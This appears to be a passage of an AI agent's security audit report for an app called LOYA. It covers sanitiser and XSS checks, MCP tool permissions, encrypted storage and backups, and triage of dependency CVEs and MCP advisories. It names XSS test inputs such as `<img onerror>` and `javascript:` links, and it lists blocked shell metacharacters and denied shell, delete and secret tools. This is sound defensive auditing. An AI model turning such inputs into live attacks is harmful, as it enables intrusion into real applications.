- Mini: `miniSetQuickHtml` with `<img onerror>`, `<svg onload>` and a `javascript:` link rendered as `<p>ok</p><a>j</a>`, and no script ran.
- Notes: an `https://` image rendered as a blocked placeholder with no `src`. Clicking it loaded the image. Serialising the editor kept the original `src`.
- Not tested: dragging a URL in from another X application (the native guard covers that case too). The Windows ACL and the WebView2 guard are pending in the Windows E2E.

**Phase 1 (before 1b)**


- `.venv_linux/bin/python3 -m unittest discover -s tests`: **1231 tests, OK** (1 skipped). The baseline before the fixes was
  1122, all OK.
- `node tests/js/run.js`: **418 passed, 0 failed**.
- Every `tests/js/*.js`: all pass (32 files, including `security_audit.js` with 42 checks). There are no reporting failures.

## 8. Phase 2 (2026-11-24)

**Scope**

- **Reporting:** `reports_*`, `report_*`, `evidence_service`, `cvss`, the export pipeline (HTML, PDF via the WebKit/WebView2 print helper, DOCX, XLSX, SARIF, CSV), the importers, both sanitisers, the preview sandbox and CSP, the AI consent flow, and the report MCP tools.
- **Terminal and WSL:** `terminal_service.py` (PTY/ConPTY, elevation, recording, jobs, redaction), `wsl_kali_service.py`, `wsl_api.py` and the PowerShell flow.
- **CVE:** `cve_service`, `cve_index`, `cve_index_updater`.
- **Targets UI.**
- **Chain diagrams:** `flow_*` and `flows_api`.
- **The 112 MCP tools.**
- **The Reporting QA leads.**
- **Dependencies.**

The storage files (`common_db`, `db_driver`, `crypto_store`, the encryption parts of `security_service`, `backup_restore`, `health_check`) were audited only; findings went to the storage agent.

**Method**

- Code reading.
- A differential sanitiser test: 38 XSS and mXSS payloads through both `RC.sanitizeHtml` (JS) and `reports_service.sanitize_html` (Python).
- An AST walk of every `@server.tool`/`resource`/`prompt` against `ai_service.permission_key`.
- Bash round-trip fuzzing of the chain-diagram shell quoters, plus cmd/PowerShell refusal checks.
- OSV against `Requirements.json` and every package the venv actually imports.
- A bridge enumeration that mirrors pywebview's own walk.
- A live re-check of the navigation guard and the confirm dialog on a sandbox copy, on Xvfb `:97`.

**Verified, no finding**

- **Sanitisers:** no dangerous output from either side. Three cosmetic differences: Python adds `alt=""`, and the two handle text left over from a stray `noscript` differently.
- **Report preview:** a `sandbox=""` iframe with CSP `default-src 'none'`. The exported HTML carries the same CSP.
- **PDF helper:**
  - WebKit: JavaScript off, plugins, file access and developer tools off, an ephemeral context, and every navigation except the `about:` document refused.
  - WebView2: script, host objects and web messages off.
- **XLSX:** never writes formulas. Report CSV/SARIF go through `csv_safe`.
- **Importers:** size and count limits; `reportsIO.apply_import` only accepts picked paths; staged uploads are confined to their own folder.
- **WSL:**
  - `ps_literal` doubles typographic single quotes and refuses control characters.
  - Every network value goes through `validate_network` and comes out canonical.
  - Distro writes use argv with `"$1"`.
- **CVE updater:** GitHub asset SHA-256 and size checks, zip and xz bomb limits, fixed hosts, and the opt-in gate.
- **MCP:**
  - All 112 tools resolve to a permission key and call `_check`, which checks the lock and then `authorize`.
  - Resources go through their tools.
  - Prompts are static.
  - Defaults: 90 Allow, 21 Deny (every shell, delete and secret tool), 1 Ask.
- **Chain diagrams:**
  - Quoting: 0 of 48 bash round-trips leaked.
  - cmd.exe refuses `& % ^ | < > " ! ( )`.
  - PowerShell escapes the typographic double quotes inside `"..."` and doubles the typographic single quotes inside `'...'`.
  - bubblewrap: `--unshare-net` by default, tmpfs over Data, Logs, Backups and the home secret folders.
  - Unreviewed and imported chains always ask first; `${raw:}` is refused for unreviewed chains.

**Re-verification of the phase 1 and 1b fixes** (many files changed after them)

- `tests/test_security_audit.py` (53 tests) and `tests/js/security_audit.js` (77 checks) cover SA-01 to SA-36 and all pass against the current tree.
- Bridge enumeration: 505 published methods. No `bind`. Open while locked: only `window`, `theme`, `focusMode`, the `security` lock/unlock calls, `update.status`/`launch_ready`, and the terminal status calls (`terminal.read` is gone).
- Live check on `:97`: `location.href`, a link click, `form.submit()` and `window.open` did not navigate, and the native guard logged the submit. In the confirm dialog, focus started on Cancel for a dangerous action, two Tabs wrapped back to it, and Esc closed it.

**Dependencies (final)**

- `pywebview` 6.2.1, `mcp` 2.2.0, `python-docx` 1.2.0, `fpdf2` 2.8.8, `starlette` 1.10.0, `python-multipart` 0.0.34, `anyio` 4.16.0, `pillow` 13.0.0, `httpx2`/`httpcore2` 2.16.2, `opentelemetry-api` 1.45.2 and `keyring` 25.7.0: no OSV advisories.
- `cryptography` 48.0.1: 3 advisories, all in PKCS#7 and X.509 code paths LOYA does not use (SA-17).
- `sqlcipher3` 0.6.5 and `argon2-cffi` 25.1.0 are installed with no advisories, but are not yet pinned in `Requirements.json`; the storage agent was asked to pin them, and OSV has to be re-run then.

**Hand-off to the storage agent** (sent)

- the SA-12 KDF, verifier and PIN-length points;
- open new DB files 0600;
- no plaintext `-wal`/`-shm` or snapshot left after lock;
- keep `_safe_extract_backup` and the audit redaction;
- SA-38.

**Final status:** 39 findings (SA-01 to SA-39 plus SA-03b; SA-31 was not used). By severity: 3 High, 15 Medium, 20 Low, 1 Info.

- **Fixed:** 37 (SA-12 and SA-38 after the storage phase 2 landed).
- **Open:** 1. SA-37 (Low) stays open by decision: LOYA's own import format wins.
- **Accepted:** 1 (SA-16).
- SA-23 is fixed in code; the real Windows check is pending in the Windows E2E.

**Residual risks added in phase 2**

- On Windows, script nodes in chain diagrams run with no OS sandbox. They are confirmed on every run when the chain is AI-made.
- LOYA's own CSV round-trip exports are not formula-safe (SA-37).
- On Linux, system site-packages remain visible to the venv. Minimum versions cover what LOYA imports, not unrelated system packages.

**Phase 2 test results (2026-11-24)**

- `.venv_linux/bin/python3 -m unittest discover -s tests`: 1724 tests, 65 errors, 1 skipped.
  - All 65 errors are the same `AttributeError: ext_agents_service has no attribute '_pin_fernet'`, in `test_cve_index` and `test_cve_intel`. The storage rebuild in progress replaced `_pin_fernet` with `Cores.secret_store`, and those CVE tests still patch the old name. The CVE agent has been told. These errors are not caused by any audit change.
  - All 60 `test_security_audit` tests pass, and so do all suites touched by this audit: reports, terminal redaction, MCP, AI, ext agents and import.
- `node tests/js/run.js`: 418 passed, 0 failed.
- All 33 `tests/js/*.js` files: 0 failed, including `security_audit.js` with 77 checks.
- The version is still 1.0.0. Nothing is committed.

**After SA-39 (2026-11-24)**

- Full suite: 1726 tests, 7 failures, 0 errors. The 65 CVE errors are gone (the CVE agent fixed the `_pin_fernet` patching).
- All 7 failures are in the Chains team's `test_flow_scripts` (6: timeout/kill-tree/isolation tests) and `test_flow_service` (1: `test_the_api_registers_flows`). Both modules pass on their own (49 and 42 tests OK), so these depend on load or test order and are not related to the audit.
- `test_security_audit` passes (53 tests). `node tests/js/run.js`: 418 passed. `security_audit.js`: 77 passed.

## 9. Final re-verification after the storage phase 2 (2026-11-24)

**SA-12, PIN and keys**
- The PBKDF2 `pin_hash` is gone. The PIN is checked by unwrapping the Argon2id key file `Data/Note_LOYA_V1.key` (m=64 MiB, t=3, p=4) with an AES-GCM tag check (`security_service._check_pin`). No verifier is left in `settings.json` to attack offline.
- KDF parameters read from a key file, including one inside a backup header, are bounds-checked (`crypto_store.validate_kdf`, `ARGON2_BOUNDS`, scrypt memory cap). A crafted backup therefore cannot force a huge KDF.
- `ENC_MIN_PIN=6` is enforced when encryption is on.
- No PIN is kept in memory. The data key is wiped at lock, after the WAL checkpoint (`_forget_session`).
- SQLCipher 4.20.0 community, built on SQLite 3.54.1. The WAL is encrypted and `temp_store=MEMORY` is set on keyed connections.

**No plaintext after lock or kill** (live test in a scratch `Data/`)
- Setup: turned encryption on, then wrote a note, a target password, Quick Space and a terminal audit event, each carrying a marker. This was done once with `lock_now` at the end and once with SIGKILL while unlocked.
- Result: `Data/` held only `Note_LOYA_V1.db`, `Note_LOYA_V1.key`, `settings.json` and `security_audit.jsonl`, all 0600. None of the markers was found by `grep -a` in any file.
- So the JSON stores (`doc_store`), the API keys (`secret_store`) and the terminal/tool audit events (encrypted `AuditEvents`) all stay inside the SQLCipher DB.
- The lifecycle events in `security_audit.jsonl` hold no command text.
- One stray item: the test's pre-encryption `.loyabak` landed in the repository's `Backups/`, because the backup folder follows the app root, not `Data/`. I deleted it.

**SA-38**
- `restore_data_backup` sets every `ChainGraphs` row back to `ai_reviewed=0` after any restore.

**`.loyabak`**
- Format: magic, a bounded header (≤64 KiB) with a validated key file, then an AES-256-GCM chunk stream. Each chunk nonce encodes its index and a final flag, so tampering, reordering and truncation are all detected.
- Decryption happens into a 0700 temp folder, and the zip inside it holds the still-encrypted DB and stores. `_safe_extract_backup` still runs on every restore.
- An encrypted backup is refused when encryption is off, and a plain one is refused when it is on.
- The live DB's `-wal`/`-shm` files are removed before the DB is replaced. A backup made under another PIN needs that PIN.

**Permissions (H-02)**
- `common_db.data_dir()` creates `Data/` 0700, and new stores and attachments are opened 0600.
- In the user's real `Data/`, a few older files are still 664/775 under the 0700 top folder. Other users cannot reach them, and the startup pass (SA-04) tightens them on the next start.

**Audit log split**
- `AUDIT_PLAINTEXT_EVENTS` (unlock, lock, PIN, encryption toggles and similar) go to `security_audit.jsonl`. With encryption on, everything else goes to the encrypted `AuditEvents` table.
- Redaction (SA-26) happens before either is written.
- Still open on the storage side: a hash chain over the audit log (`storage_migration_plan.md` section 10). This is a recommendation, not a finding.

**New modules reviewed**
- `secret_store`: works only while encryption is on and the app is unlocked, and never falls back to plaintext.
- `doc_store`: while locked, writes fail closed.
- `loyabak`: described above.
- `storage_migration`: work files go to `Data/.migrate`, mode 0700/0600, are shredded and unlinked when done, and are cleaned up by `recover()` after a crash.
- I did not edit any of them.

**OSV, final pins**
- `sqlcipher3==0.6.5`, `argon2-cffi==25.1.0` and `argon2-cffi-bindings==25.1.0`: no advisories. Their wheel SHA-256 values are recorded in `Requirements.json`.
- Every other pin: no advisories, except `cryptography` 48.0.1 (3 advisories in code paths LOYA does not use; SA-17).

**Full suite**
- `.venv_linux/bin/python3 -m unittest discover -s tests`: **1772 tests, OK** (1 skipped).
- All 40 `tests/js/*.js` files: 0 failed, including `run.js` (418) and `security_audit.js` (77).
- `test_security_audit`: 53 OK.
- The version is still 1.0.0. Nothing is committed.

**Final status:** 39 findings. 37 fixed, 1 accepted (SA-16), 1 open by decision (SA-37). SA-23 and SA-39 still need confirming in the Windows E2E.
## 10. Dependency triage (V01 to V03, 2026-11-28)
Branch `wave4/sec-v01-03` from `dev/v2.0.0` at a678510. App version 1.0.4 (unchanged). Plan sessions V01 (SBOM), V02 (scan and triage) and V03 (CI job and release check).
**Method**
- **SBOM:** `python tools/sbom.py` (standard library imports only; the installed cryptography, sqlcipher3, lxml and pillow are asked for their bundled library versions when present) builds `Docs/SBOM.json`, CycloneDX 1.6, from `Requirements.json`, the venv it runs in, `UI/vendor/`, the bundled data and the runtimes. It walks the dependency graph from the `Requirements.json` roots through the installed package metadata and evaluates the environment markers for Windows and Linux, so every transitive package is listed with its exact version and the platforms that pull it in. The native libraries inside the wheels (OpenSSL in cryptography and sqlcipher3, SQLite and SQLCipher in sqlcipher3, libxml2 and libxslt in lxml, the image and font libraries in pillow) are nested under their package with a CPE. Planned PostgreSQL parts (psycopg 3.3.9, psycopg-binary 3.3.9, psycopg-pool 3.3.3, the Zonky embedded-postgres-binaries 18.7.0 for Windows and Linux, PostgreSQL 18.7, the OpenSSL 1.1 inside the Zonky Linux build) are listed with scope `optional` and the status planned. Vendored xterm files and bundled data files carry their SHA-256; `python tools/sbom.py --check` fails when a file, a pin or a package in `Requirements.json` is not covered.
- **Committed SBOM:** built on Windows with the owner's `.venv_windows` (CPython 3.14.6): 118 components, 73 at the top level (43 required Python packages, 2 venv-only packages marked `excluded` (pip, tzdata), 2 optional group pins, 7 planned (3 PyPI, 2 Maven, 2 other), 5 vendored npm packages, 7 data sets, 7 runtimes; nested: 16 native libraries and 29 files).
- **OSV:** `python tools/vuln_scan.py` sends one `querybatch` with the public name and version of every PyPI, npm and Maven component (57 packages) and then fetches each advisory by id. Nothing else leaves the machine. Advisories that share an alias are one group; the GitHub severity is used, then a CVSS 3 vector, otherwise the group counts as unscored and is treated like high.
- **NVD:** `python tools/vuln_scan.py --nvd` looked up every runtime and native library CPE (report only, NVD matches by product name and lists other products too). Only CVEs from 2025 and later that name the component itself are triaged below.
- **Linux:** not built on this machine (the WSL Kali has no `python3-venv` and no pip). The `scan-linux` CI job builds and scans it from a distro Python venv with `--system-site-packages`, which is where old system copies show up (SA-18). V05 must run it before the release.
**Findings**
| ID | Sev | Area | File:line | Description | Status | Test |
|---|---|---|---|---|---|---|
| SA-85 | Low | Dependencies, CVE index | `Cores/Services/cve_index.py:153,233,313,339,453` | The offline CVE index is opened with the interpreter's own `sqlite3`. On the python.org Windows build of CPython 3.14.6 that is SQLite 3.50.4 with FTS5, which has 12 published library CVEs fixed in 3.53.2 or 3.54.0, among them FTS5 heap overflows from a crafted database (CVE-2026-11824, CVE-2026-119374) and CVE-2026-119373, a heap overflow in a `detail=none` FTS5 table with negative rowids and a prefix `MATCH`, which is exactly the shape of `cve_fts` and of the search in `cve_index.py:403`. Every other database goes through `db_driver` and sqlcipher3's SQLite 3.54.1. Not reachable today: the full index comes only from LOYA's own release and is checked against the SHA-256 GitHub records, deltas are JSON rows, rowids are `year*10^7+number` and cannot be negative, and FTS5 secure-delete is never turned on. Fixed in V04 (section 11): `cve_index._connect` opens every index connection through `db_driver.DRIVER`, which is sqlcipher3 with SQLite 3.54.1 and FTS5, without a key, so the index stays its own plain SQLite file in `Data/cve_index/`. The connections are not tracked, so lock and migration never wait for them, and errors are caught as `db_driver.ANY_ERROR`. Without sqlcipher3 the stdlib module is still the driver. | Fixed (V04) | `test_security_audit_v04.CveIndexDriverTests.test_sa_85_cve_index_uses_the_bundled_sqlite`, `test_dependency_audit.DependencyFindingTests.test_sa_85_cve_index_rowids_are_never_negative`, `test_sa_85_cve_index_never_turns_on_fts5_secure_delete`, `test_sa_85_full_cve_index_download_is_hash_checked`, `test_sa_85_untrusted_databases_open_through_db_driver` |
| SA-86 | Low | Dependencies, PostgreSQL bundle | `Requirements.json` (`postgres_server`), `Cores/pg_runtime.py` (`resolve_binaries`, `SERVER_SETTINGS`), `tools/sbom.py` | The Zonky `embedded-postgres-binaries-linux-amd64` 18.7.0 build carries OpenSSL 1.1 (`libcrypto.so.1.1`), which has had no public fixes since September 2023, and ICU 60. Fixed in S46 by not shipping it: on Linux `pg_runtime` uses the distribution server programs (`initdb`, `pg_ctl`, `postgres` under `/usr/lib/postgresql/<major>/bin`, the newest major wins, at least 13), which link the distribution OpenSSL 3 and get its security updates, and says `sudo apt install postgresql` when they are missing; it never unpacks an archive on Linux, and `Requirements.json` pins no Linux build. Windows ships the Zonky `embedded-postgres-binaries-windows-amd64` 18.7.0 build (jar SHA-256 `789d0261...08c3f8` from Maven Central, archive SHA-256 `a545dccb...a9e39`), which bundles OpenSSL 3.5.9 (an LTS line supported until April 2030, read from the `libcrypto-3-x64.dll` file version), recorded in the SBOM as `native:zonky-windows-openssl` with the other bundled libraries. On both platforms the server runs with `ssl=off`, listens on 127.0.0.1 only (a 0700 Unix socket in `Data/pg/run` with no TCP port on Linux), and pgcrypto is never loaded, so the bundled libssl is not reached and libcrypto only hashes SCRAM passwords. | Fixed (S46) | `test_dependency_audit.DependencyFindingTests.test_sa_86_linux_uses_the_distribution_server_and_no_zonky_linux_build_ships`, `test_sa_86_the_windows_bundle_links_a_supported_openssl_and_runs_without_tls`, `test_pg_runtime.PinTests`, `test_sbom.SbomCoverageTests.test_vendored_xterm_and_runtimes_and_the_postgres_server_are_listed` |
**OSV hits for the shipped packages (these gate CI)**
| Advisory | Package | Installed | Affected | Severity | LOYA reaches it | Decision | Test |
|---|---|---|---|---|---|---|---|
| GHSA-g6cj-pr64-35w5 (CVE-2026-69247, PYSEC-2026-3552) | cryptography | 48.0.1 | >=44.0.0, <50.0.0 | High | No. Bleichenbacher oracle in PKCS#7 EnvelopedData decryption; nothing in LOYA, mcp, pyjwt, fpdf2 or pywebview calls it (fpdf2 imports the PKCS7 padding class only). | Not reachable, accepted until 2027-05-28 (SA-17). Upgrade to 50.0.0 at the next pin refresh. | `AcceptedRiskGuardTests.test_cryptography_pkcs7_and_x509_verification_are_not_used` |
| GHSA-jwv3-5hgf-82ww (CVE-2026-69249, PYSEC-2026-3553) | cryptography | 48.0.1 | >=42.0.0, <49.0.0 | High | No. Exponential path building in `cryptography.x509.verification`; TLS uses the `ssl` module and truststore, pywebview's certificate code only runs with `ssl=True`, which LOYA never sets. | Not reachable, accepted until 2027-05-28 (SA-17). | same |
| GHSA-m2h6-j472-rp4c (CVE-2026-69248, PYSEC-2026-3554) | cryptography | 48.0.1 | >=45.0.0, <49.0.0 | Medium | No, same verifier. | Not reachable, accepted until 2027-05-28 (SA-17). | same |
No OSV advisory for any other shipped package (the 43 required Python packages at the versions in the SBOM), the five vendored xterm packages, the optional pins (claude-agent-sdk 0.2.182, keyring 25.7.0) or the planned psycopg 3.3.9, psycopg-binary 3.3.9, psycopg-pool 3.3.3 and Zonky 18.7.0 artifacts. The three entries are in `Docs/ACCEPTED-RISKS.json`. No pin was changed, so no suite rerun for an upgrade was needed.
**Published MCP advisories (security plan V2 table, checked against OSV on 2026-11-28)**
| Advisory | Component and affected range (OSV) | LOYA | Decision | Test |
|---|---|---|---|---|
| GHSA-jpw9-pfvf-9f58 (CVE-2026-52869, PYSEC-2026-3482), High | Python `mcp` below 1.27.2: HTTP sessions served without checking the authenticated principal | Pins 2.2.0, outside the range, and OSV reports no hit for it. LOYA's own token to session binding is proven in V07. | Not affected | `TriageRecordTests.test_published_mcp_advisories_are_triaged`, V07 |
| GHSA-84m7-p3x7-pcfv (CVE-2026-59951), Moderate | Python `mcp` 1.8.0 to below 1.30.0 and 2.0.0 to below 2.2.0: Streamable HTTP sessions accumulate | 2.2.0 is the fixed version (SA-17). The test refuses a pin below 2.2.0. Session cleanup is tested in V13. | Fixed by the pin | `TriageRecordTests.test_published_mcp_advisories_are_triaged`, `DependencyPinTests` |
| CVE-2025-66414 (GHSA-w48q-cv73-mx4w), High | TypeScript `@modelcontextprotocol/sdk` below 1.24.0: DNS rebinding protection off by default | LOYA ships no TypeScript SDK and no npm package other than xterm. Host and Origin checks are tested in V10. | Not used | `TriageRecordTests.test_published_mcp_advisories_are_triaged` |
| GHSA-345p-7cg4-v4c7 (CVE-2026-25536), High | TypeScript `@modelcontextprotocol/sdk` 1.10.0 to below 1.26.0: shared instances leak messages between clients | Not used. The risk class is tested for LOYA's server in V08. | Not used | same |
| GHSA-jm63-cq47-j5jp (CVE-2026-111770), High | TypeScript `@modelcontextprotocol/server` 2.0.0 to below 2.3.0: cross client delivery through shared instances | Not used. Tested as a risk class in V08. | Not used | same |
| CVE-2025-6514 (GHSA-6xpm-ggf7-wc3p), Critical | npm `mcp-remote` 0.0.5 to below 0.1.16: OS command injection when connecting to an untrusted server | LOYA ships its own stdio bridge (`mcp_cli_bridge.py`); no code, skill, template or README mentions `mcp-remote`. V14 reviews the setup paths again. | Not used | `TriageRecordTests.test_no_setup_path_or_skill_suggests_mcp_remote` |
**Runtimes and native libraries (NVD by CPE, report only)**
| Component | Version | CVEs triaged | LOYA reaches it | Decision | Test |
|---|---|---|---|---|---|
| CPython | 3.14.6 (owner's venv; CI 3.12 to 3.14) | CVE-2026-15308 (High): `html.parser.HTMLParser` CPU DoS with repeated unterminated markup declarations when fed incrementally. CVE-2026-0864 (Medium): `configparser` writes injected keys. The other 4 NVD entries are other products. | No. Every HTMLParser use in `Cores` feeds the whole document in one call (no feed in a loop), and `sanitize_html` on 1 MB of `<!--` takes milliseconds. `configparser` is not used. | Not reachable. Users get the fix with their Python updates. | `AcceptedRiskGuardTests.test_html_parser_documents_are_fed_in_one_call`, `test_report_sanitizer_stays_fast_on_repeated_markup_declarations`, `test_configparser_is_not_used` |
| OpenSSL in CPython `ssl` | 3.5.7 (python.org Windows build; the distro build on Linux) | 23 CVEs from 2026, in QUIC, DTLS, CMP, CMS, RPK, OCSP stapling, SM2, server side `SSL_set_SSL_CTX` and direct EVP ChaCha20-Poly1305 or AES-OCB use. CVE-2026-35189 (Medium): heap growth from a certificate with many CRL distribution points. | Only CVE-2026-35189, and only by a malicious HTTPS server LOYA talks to (fixed hosts for updates and CVE data, the user's AI provider): memory growth, no code execution. The rest is server side or protocol code CPython's `ssl` does not use. | Accepted: fixed by Python updates, no LOYA pin. | none (runtime) |
| OpenSSL inside the cryptography wheel | 4.0.1 | 30 CVEs, same areas plus CVE-2026-84783 (concurrent first use of one X.509 certificate) and CVE-2026-54876 (OCSP client). | No. cryptography uses it for AES-GCM, AES-CBC and HMAC (Fernet), HKDF, scrypt and PBKDF2 in LOYA; LOYA never loads or verifies certificates through cryptography. | Not reachable. Taken with the next cryptography upgrade. | `AcceptedRiskGuardTests.test_cryptography_pkcs7_and_x509_verification_are_not_used` |
| OpenSSL inside the sqlcipher3 wheel | 3.6.0 | 66 CVEs, among them CVE-2026-28386 (AES-CFB128 on AVX-512) and CMS, PKCS#12, TLS and QUIC issues. | No. SQLCipher calls libcrypto for AES-256-CBC, HMAC-SHA512, PBKDF2-HMAC-SHA512 and random bytes only. | Not reachable. | none (native) |
| SQLite inside sqlcipher3 | 3.54.1 | CVE-2026-119586 (the `sqlite3` shell `.recover` command). | No, the shell is not shipped. | Not reachable. | none |
| SQLite in the stdlib `sqlite3` | 3.50.4 (python.org Windows build) | 12 CVEs fixed in 3.53.2 or 3.54.0 (FTS5, FTS3, R-Tree, session, WAL, expression depth). CVE-2025-70873 needs the zipfile extension, which is not built in; CVE-2026-119586 is the shell. | No longer through the CVE index (SA-85 fixed in V04); only when sqlcipher3 cannot be imported. | SA-85 | SA-85 tests |
| SQLCipher | 4.20.0 community | none | | | |
| libxml2, libxslt inside the lxml wheel | 2.11.9, 1.1.45 (lxml 6.1.3 Windows wheel) | 19 libxml2 CVEs (DTD validation, catalogs, XInclude, RelaxNG, schemas, XPointer, the `xmlcatalog` tool, the libxml2 Python bindings, and overflows fixed in 2.15.4); none for libxslt. | No. lxml is used only by python-docx to build DOCX exports from its own bundled template (`Document()` with no path); LOYA parses no XML with lxml. | Not reachable. Take an lxml whose Windows wheel moves past libxml2 2.15.4. | `AcceptedRiskGuardTests.test_lxml_only_builds_docx_files_from_the_python_docx_template` |
| FreeType, Little CMS, libwebp, libavif, OpenJPEG, LibTIFF, libjpeg-turbo, zlib-ng, HarfBuzz, FriBidi inside the pillow wheel | 2.14.3, 2.19, 1.6.0, 1.4.2, 2.5.4, 4.7.2, 3.2.0, 2.3.3, 14.5.0, 1.0.16 | none by exact CPE | Pillow decodes imported report images (SA-33). A CPE that NVD spells differently also returns nothing, so this is weaker evidence than the OSV result for pillow 13.0.0 itself. | Rerun in V05. | none |
| PostgreSQL inside the Zonky Windows build (S46) | 18.7 | 2 NVD entries for other products (postgresql-ocaml, PL/php) | Only with `storage.engine` postgres, on 127.0.0.1 with SCRAM | Not affected | none |
| OpenSSL inside the Zonky Windows build (S46) | 3.5.9 | 5 NVD entries, all for other products (Mutt, OpenLDAP, mod_ssl); none names OpenSSL 3.5.9 | No: `ssl=off`, no TLS client use of libpq, no pgcrypto; libcrypto computes SCRAM hashes and random bytes | Not affected | `test_sa_86_the_windows_bundle_links_a_supported_openssl_and_runs_without_tls` |
| ICU, libxml2, Zstandard, LZ4, zlib, libcurl, GNU libiconv inside the Zonky Windows build (S46) | 77.1, 2.15.4, 1.5.7, 1.11.1, 1.4, 8.23.0, 1.19 | none by exact CPE | The cluster uses `--locale=C` (no ICU collation); the rest serve the server itself | Not affected | none |
| GNU gettext libintl inside the Zonky Windows build (S46) | 0.19.8 | CVE-2018-18751 (Critical): double free in `default_add_message` in `read-catalog.c` | No: that is the PO file reader of the gettext tools (msgfmt and friends); libintl only reads the compiled `.mo` catalogs shipped in the archive | Not reachable | none |
| OpenSSL inside the Zonky Linux build | 1.1 | Out of upstream support | Not shipped: Linux uses the distribution server (SA-86) | Fixed by not shipping it | SA-86 tests |
| Microsoft Edge WebView2 Runtime, WebKitGTK, PyGObject | provided by the system | LOYA pins no version: WebView2 is evergreen and updates with Edge, WebKitGTK and PyGObject come from the distro | Yes, they render the UI | Mitigated by OS updates (README requirements). V05 records the versions on the release test machines. | none |
**Other notes**
- The owner's `.venv_windows` also holds psycopg 3.3.9, psycopg-binary 3.3.9 and tzdata 2026.6, which `Requirements.json` does not list (installed for the PostgreSQL work). The SBOM lists them as planned or `excluded`, not as part of the install.
- The optional claude-agent-sdk group installs a bundled Claude Code CLI binary that OSV cannot see inside; V14 reviews that install path.
- Accepted risks expire on 2027-05-28. An expired entry fails the CI scan again until it is triaged anew.
**S46 update (2026-11-28)** The PostgreSQL parts are no longer planned. psycopg 3.3.9 and psycopg-binary 3.3.9 are the `optional.postgres` group (S44), psycopg-pool is not used, the Zonky Windows build is pinned in `Requirements.json` under `postgres_server` with the jar and archive SHA-256 and its bundled library versions, and Linux uses the distribution server. `tools/sbom.py` builds these from `Requirements.json` instead of a planned list, lists the optional group packages once (the venv copies used to appear a second time as `excluded`), and `--check` now also fails when the server pin, its jar hash or a bundled library version is not in the SBOM. The rebuilt `Docs/SBOM.json` has 125 components, 70 at the top level. `tools/vuln_scan.py --nvd` on it: no OSV advisory for the Zonky Windows artifact; the NVD results for the bundled libraries are triaged in the table above.
**V03 proof of the failure mode (local, never committed)** A throwaway copy of the tree got `python-multipart==0.0.6` in `Requirements.json`, and that version was installed into a separate target folder that was put first on `PYTHONPATH`. `sbom.py --check` on the committed SBOM reported `python-multipart 0.0.34 in the SBOM does not satisfy ==0.0.6` (exit 1). The rebuilt SBOM held python-multipart 0.0.6 and `vuln_scan.py` reported 9 advisory groups for it, 5 of them high and untriaged (GHSA-2jv5-9r88-3w3p, GHSA-59g5-xgcq-4qw3, GHSA-wp53-j4wj-2cfg, GHSA-5rvq-cxj2-64vf, GHSA-pp6c-gr5w-3c5g), and exited 1. On the clean tree both commands exit 0.
**What V05 must rerun:** `tools/secret_scan.py --all`; `tools/sbom.py` on Windows (commit the result) and on Linux into a temporary file; `tools/sbom.py --check`; `tools/vuln_scan.py --nvd --report <temp file>` on both; triage every new hit here; renew or drop the entries in `Docs/ACCEPTED-RISKS.json`; recheck SA-85 and SA-86; and the full suites.
## 11. MCP advisories verified (V06, 2026-11-28)
Each advisory from the v2.0.0 security plan was checked against its official OSV record (`https://api.osv.dev/v1/vulns/<id>`, which mirrors the GitHub advisory). Only the public advisory identifiers were sent.
### Advisory results
| Advisory | Aliases | Official affected range and fix | Plan entry | LOYA result | Test |
|---|---|---|---|---|---|
| GHSA-jpw9-pfvf-9f58 | CVE-2026-52869, PYSEC-2026-3482 | PyPI `mcp` from 0 up to 1.27.1, fixed in 1.27.2 (published 2026-07-16). SSE and Streamable HTTP served a session to any request that knew its id, without checking the principal that created it. The advisory says custom authentication backends must implement an equivalent check. | Range matches; the CVE alias was not in the plan | Verified. The pinned and installed `mcp` 2.2.0 is outside the range, but the SDK only binds a session to `scope["user"]`, which LOYA's own `AuthGuard` never set. Any valid LOYA token could continue another client's session: fixed as SA-120. | `test_mcp_tokens.SessionBindingTest` |
| GHSA-84m7-p3x7-pcfv | CVE-2026-59951 | PyPI `mcp` 1.8.0 to below 1.30.0 and 2.0.0 to below 2.2.0, fixed in 1.30.0 and 2.2.0 (published 2026-10-15). Stateful sessions were never reclaimed. The fix adds a 1800 s idle timeout, a cap of 10000 sessions (503 beyond it) and cleanup on DELETE. | Matches | Verified, not affected: `Requirements.json` pins `mcp==2.2.0` and 2.2.0 is installed. A test fails on any pin or install below 2.2.0. Memory over many abandoned sessions is for V13. | `test_mcp_harness.AdvisoryTest`, `HarnessBasicsTest.test_closed_session_is_gone` |
| CVE-2025-66414 | GHSA-w48q-cv73-mx4w | npm `@modelcontextprotocol/sdk` from 0, fixed in 1.24.0 (published 2025-12-02). DNS rebinding protection was off by default for HTTP servers on localhost. | Matches | Verified, not applicable: LOYA ships no TypeScript SDK. LOYA's own Host and Origin checks were tested with raw requests (V10); two parsing gaps were fixed as SA-121. | `test_mcp_transport.HostHeaderTest`, `OriginHeaderTest` |
| GHSA-345p-7cg4-v4c7 | CVE-2026-25536 | npm `@modelcontextprotocol/sdk` 1.10.0 to below 1.26.0, last affected 1.25.3 (published 2026-02-04). A reused transport or server instance could send one client's responses and notifications to another. | Range matches; the CVE alias was not in the plan | Verified, not applicable: LOYA uses the Python SDK, which builds one transport per stateful session. Two clients sending the same JSON-RPC ids at once only get their own results; V08 extends this to progress and notifications. | `test_mcp_harness.HarnessBasicsTest.test_same_request_ids_from_two_clients_stay_with_their_client` |
| GHSA-jm63-cq47-j5jp | CVE-2026-111770 | npm `@modelcontextprotocol/server` 2.0.0 to below 2.3.0 (published 2026-10-20). Messages were matched to connections by JSON-RPC id only on shared instances. | Matches | Verified, not applicable (same reason as the row above); tested as a risk class in V08. | as above |
| CVE-2025-6514 | GHSA-6xpm-ggf7-wc3p | npm `mcp-remote` 0.0.5 to below 0.1.16, critical, `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H` (published 2025-07-09). OS command injection from a crafted `authorization_endpoint` of an untrusted server. | Matches | Verified, not applicable: LOYA's CLI bridge is its own standard library script (`Cores/Bridge/mcp_cli_bridge.py`), and no file under `Cores/`, `AI Template/` or `tools/` mentions `mcp-remote`. V14 finishes the review of skills and setup docs. | `test_mcp_harness.AdvisoryTest.test_no_setup_path_installs_mcp_remote` |
## 12. MCP server security, phase 3: harness, tokens and transport (V06, V07, V10, 2026-11-28)
